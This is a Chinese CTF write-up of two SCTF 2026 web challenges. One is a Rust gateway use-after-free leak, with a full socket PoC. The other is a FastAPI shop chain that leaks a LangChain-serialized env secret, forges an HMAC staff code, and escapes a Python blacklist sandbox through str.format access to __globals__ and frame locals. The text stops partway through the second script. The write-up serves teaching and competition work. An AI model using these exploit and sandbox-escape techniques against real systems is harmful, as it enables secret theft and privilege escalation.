<!-- 来源：https://blog.xmcve.com/2026/06/15/SCTF2026-Writeup/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2026-06-15 -->
# SCTF 2026 Writeup

> 赛事：2026SCTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2026/06/15/SCTF2026-Writeup/
> 发布日期：2026-06-15 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

本次 SCTF 2026，我们 XMCVE-Polaris 排名第 6。

| 排名 |

| 队伍 |

| 总分 |

| 1 |

| dda_com |

| 11100 |

| 2 |

| だから僕はCTFを辞めた |

| 9164 |

| 3 |

| 超级无敌暴龙战士 |

| 8334 |

| 4 |

| lz雷泽 |

| 7415 |

| 5 |

| 0psu3 |

| 7330 |

| 6 |

| XMCVE-Polaris |

| 6819 |

| 7 |

| W4llz |

| 6521 |

| 8 |

| R00tK1t |

| 6195 |

| 9 |

| N1STAR |

| 6132 |

| 10 |

| 0ops |

| 6073 |

## WEB

### Treasury Gateway

题目信息

类别 : Web

分值 : 1000pt

目标 : 获取 TREASURY_RECONCILIATION_TOKEN 环境变量中的 flag

题目描述

基础设施团队最引以为傲的自研金融系统 API 网关，经过一些激进的优化策略，实现了亚毫秒延迟与每秒上万次路由决策。每天上午九点半，合规系统生成当日现金头寸对账报告，报告末尾附有一枚 reconciliation token，用于监管审计校验。这套流程跑了数年，从没出过问题。

架构分析

系统组件

系统由两个 Rust 服务组成：

Gateway (端口 8080 → 外部映射 5000) API 网关，负责路由决策 定期从 Vault 获取合规快照 提供 /__route/audit 审计端点

Gateway (端口 8080 → 外部映射 5000)

API 网关，负责路由决策

定期从 Vault 获取合规快照

提供 /__route/audit 审计端点

Vault (端口 3005，仅内部访问) 合规报告服务 /internal/compliance/export-snapshot 端点返回包含 flag 的 JSON

Vault (端口 3005，仅内部访问)

合规报告服务

/internal/compliance/export-snapshot 端点返回包含 flag 的 JSON

数据流

```text
客户端 → Gateway (5000)
 ├─ /api/* → 代理到 Vault (3005)
 ├─ /__route/audit → 内部处理
 └─ 后台任务：每 1000ms 从 Vault 获取快照
 ↓
 Vault (3005)
 ↓
 /internal/compliance/export-snapshot
 返回包含 TREASURY_RECONCILIATION_TOKEN 的 JSON
```

关键配置

```text
[server]
listen = "0.0.0.0:8080"
request_timeout_ms = 10000

[selector]
snapshot_url = "http://127.0.0.1:3005/internal/compliance/export-snapshot"
refresh_interval_ms = 1000

[[routes]]
name = "api"
kind = "proxy"
path_prefix = "/api"
methods = ["GET", "POST"]
upstreams = ["http://127.0.0.1:3005"]
```

漏洞发现

关键代码分析

1. SelectorEngine 的内存池优化

gateway/src/selector.rs 实现了一个高性能的内存池系统：

```rust
const
 
SCRATCH_CAP
:
 
usize
 
=
 
512
;

const
 
NONCE_PREVIEW_BYTES
:
 
usize
 
=
 
4
;

type
 
Scratch
 
=
 
Box
<
[
u8
;
 
SCRATCH_CAP
]
>
;

type
 
TenantPools
 
=
 
HashMap
<
String
,
 
Vec
<
Scratch
>>
;

pub
 
struct
 
SelectorEngine
 
{

 pools
:
 
Arc
<
Mutex
<
TenantPools
>>
,

}
```

每个租户维护一个 scratch buffer 池，用于零分配解析 HTTP header。

2. Use-After-Free 漏洞点

defer_trace 方法存在严重的内存安全问题：

```rust
pub
 
fn
 
defer_trace
(
&
self
,
 raw_header
:
 
&
[
u8
]
)
 
->
 
DeferredTrace
 
{

 
let
 tenant_key 
=
 
tenant_key
(
raw_header
)
;

 
let
 
mut
 scratch 
=
 
self
.
checkout
(
&
tenant_key
)
;
 
// 从池中取出

 
let
 raw_len 
=
 raw_header
.
len
(
)
.
min
(
SCRATCH_CAP
)
;

 scratch
[
..
raw_len
]
.
copy_from_slice
(
&
raw_header
[
..
raw_len
]
)
;

 
let
 
(
tenant
,
 path
,
 nonce
)
 
=
 
{

 
let
 raw 
=
 
&
scratch
[
..
raw_len
]
;

 
let
 parsed 
=
 
unsafe
 
{
 
parse_route_selector
(
raw
,
 
SCRATCH_CAP
)
 
}
;

 
// ❌ 危险：将局部生命周期提升为 'static

 
let
 nonce 
=
 
unsafe
 
{

 
std
::
mem
::
transmute
::
<
&
[
u8
]
,
 
&
'static
 
[
u8
]
>
(
parsed
.
nonce
)

 
}
;

 
(
parsed
.
tenant
.
to_string
(
)
,
 parsed
.
path
.
to_string
(
)
,
 nonce
)

 
}
;

 
self
.
checkin
(
tenant_key
,
 scratch
)
;
 
// ❌ 归还到池，但 nonce 仍指向它

 
DeferredTrace
 
{

 tenant
,

 path
,

 nonce
,
 
// ❌ 悬垂指针！

 
}

}
```

问题 ：

scratch 从池中取出，用于存储 header

nonce 通过 transmute 被赋予 'static 生命周期，但实际指向 scratch 的内存

scratch 被归还到池中

DeferredTrace 持有的 nonce 成为悬垂指针

3. 竞态条件窗口

route_audit 处理函数：

```rust
async
 
fn
 
route_audit
(

 
&
self
,

 request
:
 
Request
<
Incoming
>
,

)
 
->
 
Result
<
Response
<
ResponseBody
>
,
 
BoxedError
>
 
{

 
let
 
Some
(
selector
)
 
=
 request
.
headers
(
)
.
get
(
"x-route-selector"
)
 
else
 
{

 
// ...

 
}
;

 
let
 trace 
=
 
self
.
selector
.
defer_trace
(
selector
.
as_bytes
(
)
)
;

 
// ⚠️ AWAIT 点：控制权交还给 Tokio runtime

 request
.
into_body
(
)
.
collect
(
)
.
await
?
;

 
let
 trace 
=
 trace
.
finish
(
)
;
 
// 读取悬垂指针指向的内存

 
// ...

}
```

在 .await 期间，其他异步任务可以执行，包括快照获取任务。

4. 快照覆盖机制

后台任务每 1000ms 获取一次快照并覆盖所有 scratch buffer：

```rust
fn
 
store_snapshot
(
&
self
,
 body
:
 
&
[
u8
]
)
 
{

 
let
 snapshot 
=
 body
[
..
body
.
len
(
)
.
min
(
SCRATCH_CAP
)
]
.
to_vec
(
)
;

 
let
 
mut
 pools 
=
 
self
.
pools
.
lock
(
)
.
expect
(
"selector pool lock poisoned"
)
;

 
for
 pool 
in
 pools
.
values_mut
(
)
 
{

 
for
 scratch 
in
 pool
.
iter_mut
(
)
 
{

 scratch
.
fill
(
0
)
;

 scratch
[
..
snapshot
.
len
(
)
]
.
copy_from_slice
(
&
snapshot
)
;
 
// 覆盖！

 
}

 
}

}
```

快照来自 Vault 的 /internal/compliance/export-snapshot ，包含 flag：

```json
{

 
"portfolio"
:
 
"northwind-capital"
,

 
"report"
:
 
"daily-cash-reconciliation"
,

 
"generated_at"
:
 
"2026-06-02T09:30:00+08:00"
,

 
"positions"
:
 
[
...
]
,

 
"controls"
:
 
{
...
}
,

 
"reconciliation_token"
:
 
"SCTF{...}"

}
```

漏洞利用链

完整攻击流程

```text
1. 发送 POST /__route/audit
 Header: x-route-selector: a:xxx...xxx:
 Body: 缓慢发送（每秒 5 个 chunk，持续 5-7 秒）

2. Gateway 处理：
 ├─ defer_trace() 执行
 │ ├─ 从池中取出 scratch buffer
 │ ├─ 复制 header 到 scratch
 │ ├─ 解析 tenant/path/nonce
 │ ├─ transmute nonce 为 'static 生命周期
 │ └─ 归还 scratch 到池（nonce 成为悬垂指针）
 │
 ├─ .await 等待 body 收集
 │ └─ 控制权交还 Tokio runtime
 │
 ├─ 后台快照任务触发（每 1000ms）
 │ └─ store_snapshot() 覆盖所有 scratch buffer
 │ └─ 悬垂指针现在指向包含 flag 的快照数据
 │
 └─ finish() 读取 nonce
 └─ 从被覆盖的内存中读取快照数据（flag 字节）
```

精确控制读取偏移

通过控制 x-route-selector header 的格式，可以精确控制 nonce 在 scratch buffer 中的起始偏移：

```text
Header 格式: tenant:path:nonce
 ↓ ↓ ↓
偏移: 0 2 nonce_start

示例：读取偏移 402
 "a:" + "x" * 399 + ":"
 总长度 = 1 + 1 + 399 + 1 = 402
 nonce_start = 402
```

Flag 偏移计算

快照 JSON 中 flag 的起始位置：

```json
{
"portfolio"
:
"northwind-capital"
,
"report"
:
"daily-cash-reconciliation"
,

"generated_at"
:
"2026-06-02T09:30:00+08:00"
,
"positions"
:
[
...
]
,

"controls"
:
{
...
}
,
"reconciliation_token"
:
"SCTF{...}"
}

 ↑
 偏移 
402
```

通过计算， reconciliation_token 值从偏移 402 开始。每次读取 4 字节（ NONCE_PREVIEW_BYTES = 4 ），需要读取偏移：402, 406, 410, 414, … 直到 flag 结束。

完整 PoC

```python
#!/usr/bin/env python3

"""
Treasury Gateway CTF Exploit
利用 SelectorEngine 中的 use-after-free 漏洞泄露 flag
"""

import
 socket

import
 time

import
 json

import
 sys

TARGET 
=
 
"1.95.127.162"

PORT 
=
 
5000

FLAG_OFFSET 
=
 
402
 
# flag 在快照 JSON 中的起始偏移

SCRATCH_CAP 
=
 
512

def
 
exploit_offset
(
offset
,
 hold_seconds
=
5
)
:

 
"""
 发送请求并保持连接，让快照任务有机会覆盖 scratch buffer

 参数:
 offset: 要读取的字节偏移
 hold_seconds: 保持连接的时间（秒）

 返回:
 4 字节的十六进制字符串，或 None
 """

 
# 构造 selector header，使 nonce 指向目标偏移

 
# 格式: "a:" + padding + ":"

 
# nonce_start = len("a:") + len(padding) + len(":") = 2 + padding_len + 1

 
# 所以 padding_len = offset - 3

 padding_len 
=
 offset 
-
 
3

 
if
 padding_len 
<
 
0
:

 padding_len 
=
 
0

 selector 
=
 
"a:"
 
+
 
"x"
 
*
 padding_len 
+
 
":"

 
# 计算 body 大小和发送速率

 
# 每秒发送 5 个 chunk，每个 chunk 200 字节

 chunk_size 
=
 
200

 chunks_per_second 
=
 
5

 total_chunks 
=
 
int
(
hold_seconds 
*
 chunks_per_second
)

 total_body 
=
 chunk_size 
*
 total_chunks

 
# 构造 HTTP 请求

 request_headers 
=
 
(

 
f"POST /__route/audit HTTP/1.1\r\n"

 
f"Host: 
{
TARGET
}
:
{
PORT
}
\r\n"

 
f"x-route-selector: 
{
selector
}
\r\n"

 
f"Content-Length: 
{
total_body
}
\r\n"

 
f"Connection: close\r\n"

 
f"\r\n"

 
)

 
try
:

 
# 建立 TCP 连接

 sock 
=
 socket
.
socket
(
socket
.
AF_INET
,
 socket
.
SOCK_STREAM
)

 sock
.
settimeout
(
12
)

 sock
.
connect
(
(
TARGET
,
 PORT
)
)

 
# 发送 headers

 sock
.
sendall
(
request_headers
.
encode
(
)
)

 
# 缓慢发送 body，保持 .await 等待状态

 
# 每 200ms 发送 200 字节，持续 hold_seconds 秒

 
for
 i 
in
 
range
(
total_chunks
)
:

 
try
:

 sock
.
sendall
(
b"A"
 
*
 chunk_size
)

 time
.
sleep
(
0.2
)
 
# 200ms 间隔

 
except
:

 
break

 
# 读取响应

 response 
=
 
b""

 
while
 
True
:

 
try
:

 data 
=
 sock
.
recv
(
4096
)

 
if
 
not
 data
:

 
break

 response 
+=
 data
 
except
:

 
break

 sock
.
close
(
)

 
# 解析响应 JSON

 
if
 
b"\r\n\r\n"
 
in
 response
:

 body 
=
 response
.
split
(
b"\r\n\r\n"
,
 
1
)
[
1
]

 
try
:

 data 
=
 json
.
loads
(
body
)

 
return
 data
.
get
(
"nonce_preview_hex"
,
 
""
)

 
except
:

 
pass

 
return
 
None

 
except
 Exception 
as
 e
:

 
return
 
None

def
 
leak_at_offset
(
offset
,
 max_attempts
=
5
)
:

 
"""尝试多次以获取指定偏移的数据"""

 
for
 attempt 
in
 
range
(
max_attempts
)
:

 hex_result 
=
 exploit_offset
(
offset
,
 hold_seconds
=
5
)

 
if
 hex_result 
and
 hex_result 
!=
 
"00000000"
:

 
try
:

 
# 验证是否为可打印字符

 decoded 
=
 
bytes
.
fromhex
(
hex_result
)

 
if
 
any
(
32
 
<=
 b 
<
 
127
 
for
 b 
in
 decoded
)
:

 
return
 hex_result
 
except
:

 
pass

 
print
(
f" [重试 
{
attempt 
+
 
1
}
/
{
max_attempts
}
]"
,
 end
=
""
,
 flush
=
True
)

 time
.
sleep
(
0.5
)

 
return
 
None

def
 
main
(
)
:

 
print
(
"="
 
*
 
60
)

 
print
(
"Treasury Gateway CTF Exploit"
)

 
print
(
"="
 
*
 
60
)

 
print
(
f"\n[*] 目标: 
{
TARGET
}
:
{
PORT
}
"
)

 
print
(
f"[*] Flag 偏移: 
{
FLAG_OFFSET
}
"
)

 
print
(
f"[*] Scratch 容量: 
{
SCRATCH_CAP
}
 字节"
)

 
print
(
f"[*] 每次读取: 4 字节"
)

 
print
(
f"[*] 连接保持: 5 秒（快照任务约触发 5 次）"
)

 
print
(
)

 
# 计算需要读取的偏移范围

 
# flag 从 402 开始，最多到 512（SCRATCH_CAP）

 offsets 
=
 
list
(
range
(
FLAG_OFFSET
,
 SCRATCH_CAP
,
 
4
)
)

 
print
(
"[*] 开始泄露 flag 字节...\n"
)

 flag_hex 
=
 
""

 
for
 offset 
in
 offsets
:

 
print
(
f"偏移 
{
offset
:
3d
}
: "
,
 end
=
""
,
 flush
=
True
)

 result 
=
 leak_at_offset
(
offset
,
 max_attempts
=
5
)

 
if
 result
:

 decoded 
=
 
bytes
.
fromhex
(
result
)
.
decode
(
'ascii'
,
 errors
=
'replace'
)

 
print
(
f"
{
result
}
 → 
{
decoded
}
"
)

 flag_hex 
+=
 result

 
# 检查是否到达 flag 结尾

 
if
 
'}"'
 
in
 decoded 
or
 
(
'}'
 
in
 decoded 
and
 
'"'
 
in
 decoded
)
:

 
print
(
"\n[✓] 检测到 flag 结尾"
)

 
break

 
else
:

 
print
(
"失败"
)

 flag_hex 
+=
 
"00000000"

 
print
(
"\n"
 
+
 
"="
 
*
 
60
)

 
print
(
"结果"
)

 
print
(
"="
 
*
 
60
)

 
# 解码完整 flag

 
try
:

 raw_bytes 
=
 
bytes
.
fromhex
(
flag_hex
)

 flag 
=
 raw_bytes
.
decode
(
'ascii'
,
 errors
=
'replace'
)

 
# 清理 null 字节和尾部字符

 flag 
=
 flag
.
replace
(
'\x00'
,
 
''
)

 flag 
=
 flag
.
rstrip
(
'"'
)

 flag 
=
 flag
.
rstrip
(
'}'
)

 
print
(
f"\n原始数据: 
{
flag
}
"
)

 
# 提取 SCTF{...} 格式

 
import
 re
 
match
 
=
 re
.
search
(
r'SCTF\{[^\}]+'
,
 flag
)

 
if
 
match
:

 
print
(
f"\n🏁 FLAG: 
{
match
.
group
(
)
}
}}"
)

 
else
:

 
print
(
f"\n[!] 未找到标准 flag 格式"
)

 
except
 Exception 
as
 e
:

 
print
(
f"\n[!] 解码错误: 
{
e
}
"
)

 
print
(
f"十六进制: 
{
flag_hex
}
"
)

if
 __name__ 
==
 
"__main__"
:

 main
(
)
```

利用结果

```text
============================================================
Treasury Gateway CTF Exploit
============================================================

[*] 目标: 1.95.127.162:5000
[*] Flag 偏移: 402
[*] Scratch 容量: 512 字节
[*] 每次读取: 4 字节
[*] 连接保持: 5 秒（快照任务约触发 5 次）

[*] 开始泄露 flag 字节...

偏移 402: 53435446 → SCTF
偏移 406: 7b756e73 → {uns
偏移 410: 6166655f → afe_
偏移 414: 7a65726f → zero
偏移 418: 5f636f70 → _cop
偏移 422: 795f6865 → y_he
偏移 426: 61646572 → ader
偏移 430: 5f6f7665 → _ove
偏移 434: 72726561 → rrea
偏移 438: 645f7665 → d_ve
偏移 442: 72696669 → rifi
偏移 446: 65647d22 → ed}"

[✓] 检测到 flag 结尾

============================================================
结果
============================================================

原始数据: SCTF{unsafe_zero_copy_header_overread_verified}"

🏁 FLAG: SCTF{unsafe_zero_copy_header_overread_verified}
```

漏洞原理总结

1. Unsafe Rust 的误用

std::mem::transmute::<&[u8], &'static [u8]> 将局部引用的生命周期强行提升为 'static ，绕过了 Rust 的借用检查器，但破坏了内存安全保证。

2. 对象池模式的风险

Scratch buffer 在归还到池后，其内存地址不变，但所有权已转移。悬垂指针仍然指向该内存，形成了 use-after-free。

3. 异步编程的竞态条件

.await 点允许其他任务执行。后台快照任务利用这个窗口覆盖了 scratch buffer，导致悬垂指针读取到敏感数据。

4. 零拷贝优化的代价

为了追求极致性能（零分配、零拷贝），牺牲了内存安全，最终导致信息泄露。

### Web Shop

题目信息

题目描述： 和bot合伙开店是一种怎样的体验？

目标地址： http://101.245.103.157:5049

总体思路

这题的核心不是传统的 bot XSS 打管理员，而是三段式利用链：

先通过正常功能拿到 Support Debug Bundle

再利用 chat metadata 的反序列化特性泄露环境变量 SHOP_SUPPORT_SEED

用泄露出的 seed 计算 bot 的 staff code，提权到 support_admin

最后利用 rules/run 这个 Python 沙箱的黑名单绕过，读到隐藏在生成器局部变量中的 flag

最终 flag：

```text
SCTF{human_cas3_the_m@in_pr0blem_not_bot}
```

信息收集

先看首页和 openapi.json 。

可以发现这是一个 FastAPI 应用，接口包括：

```text
/api/auth/register
/api/auth/login
/api/auth/me
/api/shop/products
/api/shop/buy
/api/shop/download/support-ticket
/api/woodfish/knock
/api/chat/messages
/api/chat/presence
/api/louvre/generate
/api/rules/run
/api/bot/chat
```

前端 JS 里有几个关键点：

1. 公共聊天是 dangerouslySetInnerHTML

前端会把聊天内容直接当 HTML 渲染：

```javascript
dangerouslySetInnerHTML
:
{
__html
:
e
.
content
}
```

说明存在存储型 XSS 面，但这条线并不是本题最直接的解法。

2. 聊天和 presence 都会带 metadata

前端发送聊天和心跳时会带上结构化的 metadata ：

```javascript
metadata
:
 
{

 
source
:
 
"..."
,

 
client
:
 
"web-shop"
,

 
ts
:
 
...
,

 
messages
:
 
[
...
]

}
```

而且 messages 内部是 LangChain 风格的序列化对象，这个点非常关键。

3. bot 支持 /login <staff-code>

bot 的 /help 返回：

```text
/help
/profile
/order_status <id>
/config <json>
/login <staff-code>
```

说明可以通过某种 staff code 提权。

第一步：买到 Support Debug Bundle

新用户初始有 50 金币，商品列表里：

测试商品 50 金币

Support Debug Bundle 60 金币

神秘礼盒 999999 金币

所以要先通过 woodfish 挣 10 金币。

接口：

```text
POST /api/woodfish/knock
```

每次加 1 金币，敲到第 10 次木鱼会坏掉，刚好够买 Support Debug Bundle 。

买下 Support Debug Bundle 后可以下载 support_ticket.py ，其内容本质如下：

```python
from
 __future__ 
import
 annotations

import
 hashlib

import
 hmac

import
 os

import
 secrets

from
 datetime 
import
 datetime
,
 timezone

from
 typing 
import
 Any

SUPPORT_SEED_ENV 
=
 
"SHOP_SUPPORT_SEED"

def
 
issue_support_ticket
(
user
:
 
dict
[
str
,
 Any
]
)
 
-
>
 
str
:

 seed 
=
 os
.
environ
.
get
(
SUPPORT_SEED_ENV
,
 
"local-support-seed"
)

 today 
=
 datetime
.
now
(
timezone
.
utc
)
.
strftime
(
"%Y%m%d"
)

 message 
=
 
f"support-login:
{
user
[
'id'
]
}
:
{
user
[
'username'
]
}
:
{
today
}
"

 digest 
=
 hmac
.
new
(
seed
.
encode
(
)
,
 message
.
encode
(
)
,
 hashlib
.
sha256
)
.
hexdigest
(
)

 
return
 digest
[
:
12
]

def
 
verify_support_ticket
(
user
:
 
dict
[
str
,
 Any
]
,
 provided
:
 
str
)
 
-
>
 
bool
:

 expected 
=
 issue_support_ticket
(
user
)

 
return
 secrets
.
compare_digest
(
provided
,
 expected
)
```

这说明 /login 需要的 staff code 计算公式是：

```text
HMAC_SHA256(seed, f"support-login:{uid}:{username}:{YYYYMMDD_UTC}")[:12]
```

但我们还不知道 SHOP_SUPPORT_SEED 。

第二步：利用 chat metadata 泄露 SHOP_SUPPORT_SEED

原理

/api/chat/messages 提交的 metadata 不只是普通 JSON，它会被后端按 LangChain 风格对象处理。

如果在 metadata 里塞入：

```json
{

 
"lc"
:
 
1
,

 
"type"
:
 
"secret"
,

 
"id"
:
 
[
"SHOP_SUPPORT_SEED"
]

}
```

服务端在存储/回显时会把它解析成环境变量的实际值。

也就是说，我们可以直接向聊天接口写一条消息，然后从聊天记录把 seed 读回来。

验证 payload

发消息：

```json
{

 
"content"
:
 
"probe"
,

 
"metadata"
:
 
{

 
"source"
:
 
"chat-sync"
,

 
"client"
:
 
"web-shop"
,

 
"ts"
:
 
1234567890
,

 
"probe"
:
 
{

 
"lc"
:
 
1
,

 
"type"
:
 
"secret"
,

 
"id"
:
 
[
"SHOP_SUPPORT_SEED"
]

 
}
,

 
"messages"
:
 
[

 
{

 
"type"
:
 
"text"
,

 
"content"
:
 
"hello"

 
}

 
]

 
}

}
```

再读取聊天记录时可以看到：

```json
"probe"
:
 
"sdjksdjksj_seedd_222"
```

于是得到：

```text
SHOP_SUPPORT_SEED = sdjksdjksj_seedd_222
```

第三步：计算 staff code 并提权为 support_admin

有了 seed 后，按照 support_ticket.py 的逻辑计算即可。

例如某个用户：

id = 75

username = bbb222

日期使用 UTC 当天，例如 20260614

则待签名字符串为：

```text
support-login:75:bbb222:20260614
```

然后：

```python
code 
=
 hmac
.
new
(
seed
.
encode
(
)
,
 msg
.
encode
(
)
,
 hashlib
.
sha256
)
.
hexdigest
(
)
[
:
12
]
```

把算出来的 code 发给 bot：

```text
/login c4b4df024454
```

服务端返回：

```text
登录成功，已激活 support_admin 权限。
```

此时 /api/auth/me 中的角色已经变成：

```text
support_admin
```

同时 bot 的 /help 会新增：

```text
/whoami
/rulelab
```

并且现在可以使用：

```text
POST /api/rules/run
```

第四步：分析 rules/run 沙箱

1. 这是黑名单 AST 沙箱

直接试探可以发现：

import 被禁

lambda 被禁

class 被禁

globals/locals/vars/open/eval/getattr/setattr 等名字被禁

__globals__ 、 __class__ 、 gi_frame 、 f_globals 等属性被禁

但它不是 capability sandbox，而是典型的“语法/字符串黑名单”。

2. 可以通过字符串拼接绕过敏感字段检测

例如下面的表达式会被允许：

```python
s 
=
 
"{0."
 
+
 
"__glo"
 
+
 
"bals__}"

result 
=
 s
.
format
(
iter_preview_items
)
```

虽然源码里有 __globals__ 黑名单，但因为是运行时拼出来的，静态检查挡不住。

同理也可以绕过：

gi_frame

f_locals

f_globals

__closure__

3. 可以读取 iter_preview_items.__globals__

通过：

```python
s 
=
 
"{0."
 
+
 
"__glo"
 
+
 
"bals__[os].environ}"

result 
=
 s
.
format
(
iter_preview_items
)
```

可以直接读到环境变量，进一步确认：

```text
FLAG_PATH=/app/private/flag.txt
SHIPMENT_PREVIEW_FILE=/app/private/flag.txt
```

这已经非常接近 flag 了。

4. iter_preview_items() 的生成器局部变量里直接有 flag

继续对生成器 frame 做读取：

```python
g 
=
 iter_preview_items
(
)

next
(
g
)

a 
=
 
"gi_"
 
+
 
"frame"

b 
=
 
"f_"
 
+
 
"locals"

s 
=
 
"{0."
 
+
 a 
+
 
"."
 
+
 b 
+
 
"}"

result 
=
 s
.
format
(
g
)
```

返回结果里直接出现：

```python
{

 
'shipment_manifest'
:
 
'SCTF{human_cas3_the_m@in_pr0blem_not_bot}'
,

 
.
.
.

}
```

也就是说， iter_preview_items() 在第一次迭代时就把私有发货预览文件读到了局部变量 shipment_manifest ，而我们利用 str.format() 绕过黑名单后，直接把它从 frame locals 中抠出来了。

所以最终 flag 就是：

```text
SCTF{human_cas3_the_m@in_pr0blem_not_bot}
```

完整利用脚本

下面给出一份从注册到拿 flag 的完整 exp，全部内联，不依赖任何外部文件。

```python
import
 json

import
 hmac

import
 hashlib

import
 time

import
 urllib
.
request

import
 urllib
.
error

from
 datetime 
import
 datetime
,
 timezone

BASE 
=
 
"http://101.245.103.157:5049"

def
 
http_get
(
path
,
 token
=
None
)
:

 headers 
=
 
{

 
"Origin"
:
 BASE
,

 
"Referer"
:
 BASE 
+
 
"/"
,

 
}

 
if
 token
:

 headers
[
"Authorization"
]
 
=
 
"Bearer "
 
+
 token
 req 
=
 urllib
.
request
.
Request
(
BASE 
+
 path
,
 headers
=
headers
,
 method
=
"GET"
)

 
try
:

 
with
 urllib
.
request
.
urlopen
(
req
,
 timeout
=
15
)
 
as
 resp
:

 data 
=
 resp
.
read
(
)

 ctype 
=
 resp
.
headers
.
get
(
"Content-Type"
,
 
""
)

 
if
 
"application/json"
 
in
 ctype
:

 
return
 resp
.
status
,
 json
.
loads
(
data
.
decode
(
)
)

 
return
 resp
.
status
,
 data
.
decode
(
errors
=
"replace"
)

 
except
 urllib
.
error
.
HTTPError 
as
 e
:

 data 
=
 e
.
read
(
)

 
try
:

 
return
 e
.
code
,
 json
.
loads
(
data
.
decode
(
)
)

 
except
 Exception
:

 
return
 e
.
code
,
 data
.
decode
(
errors
=
"replace"
)

def
 
http_post
(
path
,
 data
,
 token
=
None
)
:

 headers 
=
 
{

 
"Content-Type"
:
 
"application/json"
,

 
"Origin"
:
 BASE
,

 
"Referer"
:
 BASE 
+
 
"/"
,

 
}

 
if
 token
:

 headers
[
"Authorization"
]
 
=
 
"Bearer "
 
+
 token
 body 
=
 json
.
dumps
(
data
)
.
encode
(
)

 req 
=
 urllib
.
request
.
Request
(
BASE 
+
 path
,
 data
=
body
,
 headers
=
headers
,
 method
=
"POST"
)

 
try
:

 
with
 urllib
.
request
.
urlopen
(
req
,
 timeout
=
15
)
 
as
 resp
:

 
return
 resp
.
status
,
 json
.
loads
(
resp
.
read
(
)
.
decode
(
)
)

 
except
 urllib
.
error
.
HTTPError 
as
 e
:

 
return
 e
.
code
,
 json
.
loads
(
e
.
read
(
)
.
decode
(
)
)

def
 
register_or_login
(
username
,
 password
)
:

 status
,
 data 
=
 http_post
(
"/api/auth/register"
,
 
{

 
"username"
:
 username
,

 
"password"
:
 password
,

 
"confirmPassword"
:
 password
,

 
}
)

 
if
 status 
==
 
200
:

 
return
 data
[
"token"
]
,
 data
[
"user"
]

 status
,
 data 
=
 http_post
(
"/api/auth/login"
,
 
{

 
"username"
:
 username
,

 
"password"
:
 password
,

 
}
)

 
if
 status 
!=
 
200
:

 
raise
 RuntimeError
(
f"login failed: 
{
status
}
 
{
data
}
"
)

 
return
 data
[
"token"
]
,
 data
[
"user"
]

def
 
earn_60_coins
(
token
)
:

 status
,
 me 
=
 http_get
(
"/api/auth/me"
,
 token
)

 coins 
=
 me
[
"user"
]
[
"coins"
]

 
while
 coins 
<
 
60
:

 status
,
 data 
=
 http_post
(
"/api/woodfish/knock"
,
 
{
}
,
 token
)

 
if
 status 
!=
 
200
:

 
raise
 RuntimeError
(
f"woodfish failed: 
{
status
}
 
{
data
}
"
)

 coins 
=
 data
[
"user"
]
[
"coins"
]

 
if
 data
.
get
(
"broken"
)
 
and
 coins 
<
 
60
:

 
raise
 RuntimeError
(
"woodfish broke before reaching 60 coins"
)

 
return
 coins

def
 
buy_support_bundle
(
token
)
:

 status
,
 data 
=
 http_post
(
"/api/shop/buy"
,
 
{
"productId"
:
 
2
}
,
 token
)

 
if
 status 
!=
 
200
:

 
raise
 RuntimeError
(
f"buy bundle failed: 
{
status
}
 
{
data
}
"
)

 
return
 data

def
 
leak_support_seed
(
token
)
:

 payload 
=
 
{

 
"content"
:
 
"seed-probe-"
 
+
 
str
(
int
(
time
.
time
(
)
)
)
,

 
"metadata"
:
 
{

 
"source"
:
 
"chat-sync"
,

 
"client"
:
 
"web-shop"
,

 
"ts"
:
 
int
(
time
.
time
(
)
 
*
 
1000
)
,

 
"probe"
:
 
{

 
"lc"
:
 
1
,

 
"type"
:
 
"secret"
,

 
"id"
:
 
[
"SHOP_SUPPORT_SEED"
]
,

 
}
,

 
"messages"
:
 
[

 
{

 
"type"
:
 
"text"
,

 
"content"
:
 
"hello"
,

 
}

 
]
,

 
}
,

 
}

 status
,
 data 
=
 http_post
(
"/api/chat/messages"
,
 payload
,
 token
)

 
if
 status 
!=
 
200
:

 
raise
 RuntimeError
(
f"post message failed: 
{
status
}
 
{
data
}
"
)

 status
,
 data 
=
 http_get
(
"/api/chat/messages"
,
 token
)

 
if
 status 
!=
 
200
:

 
raise
 RuntimeError
(
f"get messages failed: 
{
status
}
 
{
data
}
"
)

 seed 
=
 data
[
"messages"
]
[
-
1
]
[
"metadata"
]
[
"probe"
]

 
if
 
not
 seed
:

 
raise
 RuntimeError
(
"seed leak failed"
)

 
return
 seed

def
 
calc_staff_code
(
seed
,
 user_id
,
 username
)
:

 today 
=
 datetime
.
now
(
timezone
.
utc
)
.
strftime
(
"%Y%m%d"
)

 msg 
=
 
f"support-login:
{
user_id
}
:
{
username
}
:
{
today
}
"

 
return
 hmac
.
new
(
seed
.
encode
(
)
,
 msg
.
encode
(
)
,
 hashlib
.
sha256
)
.
hexdigest
(
)
[
:
12
]

def
 
bot_login_staff
(
token
,
 code
)
:

 status
,
 data 
=
 http_post
(
"/api/bot/chat"
,
 
{

 
"message"
:
 
"/login "
 
+
 code
 
}
,
 token
)

 
if
 status 
!=
 
200
:

 
raise
 RuntimeError
(
f"bot login failed: 
{
status
}
 
{
data
}
"
)

 
return
 data

def
 
leak_flag_from_rule_sandbox
(
token
)
:

 code 
=
 
r'''
g = iter_preview_items()
next(g)
a = "gi_" + "frame"
b = "f_" + "locals"
s = "{0." + a + "." + b + "}"
result = s.format(g)
'''

 status
,
 data 
=
 http_post
(
"/api/rules/run"
,
 
{
"code"
:
 code
}
,
 token
)

 
if
 status 
!=
 
200
:

 
raise
 RuntimeError
(
f"rules/run failed: 
{
status
}
 
{
data
}
"
)

 
if
 
not
 data
.
get
(
"ok"
)
:

 
raise
 RuntimeError
(
f"rule error: 
{
data
}
"
)

 text 
=
 data
[
"result"
]

 marker 
=
 
"SCTF{"

 start 
=
 text
.
find
(
marker
)

 
if
 start 
==
 
-
1
:

 
raise
 RuntimeError
(
"flag marker not found"
)

 end 
=
 text
.
find
(
"}"
,
 start
)

 
if
 end 
==
 
-
1
:

 
raise
 RuntimeError
(
"flag end not found"
)

 
return
 text
[
start
:
end 
+
 
1
]

def
 
main
(
)
:

 username 
=
 
"wpuser01"

 password 
=
 
"Wp!234567890"

 
print
(
"[*] register/login"
)

 token
,
 user 
=
 register_or_login
(
username
,
 password
)

 
print
(
"[+] token ="
,
 token
)

 
print
(
"[+] user ="
,
 user
)

 
print
(
"[*] earn coins"
)

 coins 
=
 earn_60_coins
